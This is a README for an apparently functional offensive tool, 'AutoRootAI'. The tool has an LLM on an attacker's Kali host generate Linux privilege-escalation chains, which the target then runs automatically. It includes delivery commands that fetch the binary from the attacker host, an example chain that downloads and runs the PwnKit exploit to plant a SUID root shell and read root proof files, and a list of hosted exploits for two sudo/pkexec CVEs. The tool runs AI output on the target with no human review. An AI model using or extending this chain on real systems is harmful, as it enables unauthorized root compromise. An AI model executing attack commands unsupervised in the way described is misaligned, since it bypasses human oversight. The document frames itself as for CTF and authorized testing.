# Project AutoRootAI

![Rust](https://img.shields.io/badge/Language-Rust-orange)
![Python](https://img.shields.io/badge/Language-Python-yellow)
![Platform](https://img.shields.io/badge/Platform-Linux-red)
![AI](https://img.shields.io/badge/Core-Groq%20LLM-purple)
![Category](https://img.shields.io/badge/Category-Red%20Team%20%2F%20PrivEsc-critical)
![Status](https://img.shields.io/badge/Status-Active-brightgreen)

```text
 █████╗ ██╗   ██╗████████╗ ██████╗ ██████╗  ██████╗  ██████╗ ████████╗ █████╗ ██╗
██╔══██╗██║   ██║╚══██╔══╝██╔═══██╗██╔══██╗██╔═══██╗██╔═══██╗╚══██╔══╝██╔══██╗██║
███████║██║   ██║   ██║   ██║   ██║██████╔╝██║   ██║██║   ██║   ██║   ███████║██║
██╔══██║██║   ██║   ██║   ██║   ██║██╔══██╗██║   ██║██║   ██║   ██║   ██╔══██║██║
██║  ██║╚██████╔╝   ██║   ╚██████╔╝██║  ██║╚██████╔╝╚██████╔╝   ██║   ██║  ██║██║
╚═╝  ╚═╝ ╚═════╝    ╚═╝    ╚═════╝ ╚═╝  ╚═╝ ╚═════╝  ╚═════╝    ╚═╝   ╚═╝  ╚═╝╚═╝
                       v1.1 - AI Powered Privilege Escalation
```

AutoRootAI is a Rust tool that uses AI and automation to gain root access on a Linux target in a single run.

It collects local privilege-escalation recon, sends it to an LLM brain running on the attacker's Kali machine, receives back a fully **non-interactive** exploit chain, executes it on the target, and verifies whether root was obtained (printing proof/flag output automatically).

---

## 🏗️ Architecture (Brain / Executor Split)

Many CTF and OffSec targets have no outbound internet access, so the target cannot call Groq directly. AutoRootAI therefore splits the work:

```text
┌──────────────────────────┐        POST /recon        ┌───────────────────────────┐
│   TARGET (Rust executor) │ ────────────────────────▶ │   KALI (brain.py)         │
│                          │                           │                           │
│  - SUID check            │                           │  - receives recon         │
│  - SUDO check            │ ◀──────────────────────── │  - calls Groq LLM         │
│  - GROUPS check          │        ACTION command     │  - parses SEVERITY/ACTION │
│  - KERNEL check          │                           │                           │
│  - CREDS check           │ ─── POST /result ───────▶ │  - logs result            │
│  - TOOLBOX check         │                           │                           │
│  - executes ACTION       │                           │  - also serves:           │
│  - checks root output    │                           │      /AutoRootAI          │
└──────────────────────────┘                           │      /exploits/<file>     │
                                                       └───────────────────────────┘
Target side (Rust binary)
Runs 6 recon modules:

suid — find / -perm -4000 2>/dev/null

sudo — sudo -l

groups — id / group membership

kernel — uname -a

creds — searches for plaintext credentials / history / scripts

toolbox — checks which tools exist (gcc, python3, wget, git, nc, bash, perl, etc.)

Sends recon + ATTACKER_URL + TOOLBOX to BRAIN_URL/recon.

Receives the AI's ACTION: (a single non-interactive shell chain).

Runs it with bash -c and stdin closed.

Detects root via uid=0 / euid=0 / id -u output and prints [+] ROOT ACHIEVED!.

Sends stdout/result back to BRAIN_URL/result.

Kali side (Python brain)
brain.py listens on :8888:

/AutoRootAI — serves the compiled Rust target binary

/exploits/<file> — serves pre-hosted exploits (e.g. PwnKit)

/recon — calls Groq with the recon + toolbox + attacker URL and returns the ACTION

/result — prints the target's execution result
```

## 🚀 Usage
1. Prepare Kali (brain)
```bash
cd AutoRootAI
export GROQ_API_KEY="your key"
python3 brain.py
Brain starts on http://<KALI_IP>:8888.
```

2. Build the Linux target binary
On Kali with cargo-zigbuild (needed for older glibc targets like Debian 10):

```bash
rustup default stable
cargo zigbuild --release --target x86_64-unknown-linux-gnu.2.28
cp target/x86_64-unknown-linux-gnu/release/AutoRootAI deploy/AutoRootAI
```

3. Deliver to target and run
From the target shell:

```bash
wget http://<KALI_IP>:8888/AutoRootAI -O /tmp/AutoRootAI
chmod +x /tmp/AutoRootAI
export BRAIN_URL="http://<KALI_IP>:8888"
./AutoRootAI
AutoRootAI will:

print the recon results,

send them to the brain,

download and execute the AI's exploit chain from the Kali HTTP server (e.g. PwnKit),

print [ACTION STDOUT] including euid=0(root) and proof/flag files,

print [+] ROOT ACHIEVED!
```

## 🧪 Example (OffSec Debian 10 - PwnKit)
Recon identifies /usr/bin/pkexec and wget/python3 available (no gcc/git/internet).

The AI returns:

```bash
wget http://<KALI_IP>:8888/exploits/PwnKit -O /tmp/PwnKit && \
chmod +x /tmp/PwnKit && \
(printf 'cp /bin/bash /tmp/rb\nchmod u+s /tmp/rb\nexit\n' | /tmp/PwnKit) && \
/tmp/rb -p -c 'id; cat /root/proof.txt /root/local.txt /home/*/local.txt 2>/dev/null'
```

Target executes it automatically and prints root proof:

```text
[ACTION STDOUT]
uid=33(www-data) gid=33(www-data) euid=0(root) groups=33(www-data)
<proof.txt contents>

[+] ROOT ACHIEVED!
(A child process cannot upgrade the parent shell's UID; AutoRootAI verifies root via the exploit output and leaves the SUID root shell at /tmp/rb, available with /tmp/rb -p.)
```

## 🧰 Modules / Vulnerability Classes

| Module | What it checks |
|---|---|
| `suid` | SUID binaries (`find / -perm -4000`) |
| `sudo` | `sudo -l` misconfigurations (NOPASSWD, etc.) |
| `groups` | Dangerous group membership (e.g. `docker`, `lxd`) |
| `kernel` | Kernel version / old local exploit candidates |
| `caps` | Linux capabilities (`getcap -r / 2>/dev/null`) |
| `cron` | Cron files, writable cron/systemd files, systemd timers |
| `creds` | Plaintext credentials, history, scripts |
| `toolbox` | Available tools so the AI only proposes runnable commands |

Tests live under `tests/` (`suid_test.rs`, `sudo_test.rs`, `kernel_test.rs`, `groups_test.rs`, `creds_test.rs`) and validate AI output for vulnerable and non-vulnerable fake recon.

```bash
# Run all tests (requires GROQ_API_KEY + NO_PROXY)
export NO_PROXY="*"
cargo test -- --nocapture
```
 
## 📦 Hosted Exploits

`brain.py` serves pre-hosted, ready-to-run exploits from `deploy/exploits/` at `ATTACKER_URL/exploits/<file>`. The AI is prompted to pick the one matching the recon.

| File | Vulnerability | Requirements on target | Trigger condition |
|---|---|---|---|
| `PwnKit` | CVE-2021-4034 (pkexec SUID) | `/usr/bin/pkexec` has SUID bit | `pkexec` appears in SUID list |
| `exploit_nss.py` | CVE-2021-3156 (sudo Baron Samedit) | `sudo` version 1.8.2–1.8.31p2 or 1.9.0–1.9.5p1, `python3` available | `[version]` in sudo recon shows a vulnerable version |

> `exploit_nss.py` creates `libnss_*` files in the current directory, so the AI is prompted to `cd /tmp` before running it.

## 🗺️ Roadmap
□ Host more pre-compiled exploit binaries in deploy/exploits/ (kernel exploits, sudo baron samediton, etc.)

□ Auto-exec /tmp/rb -p for an immediate interactive root shell

□ Add more recon modules (capabilities, cron/systemd, NFS, env secrets)

□ Support multiple exploit retries if the first ACTION fails

□ Improve report output (findings + remediation summary)


## ⚠️ Disclaimer
This project is for educational, authorized penetration testing, and CTF/OffSec lab use only. Do not use against systems you do not own or have explicit written permission to test.
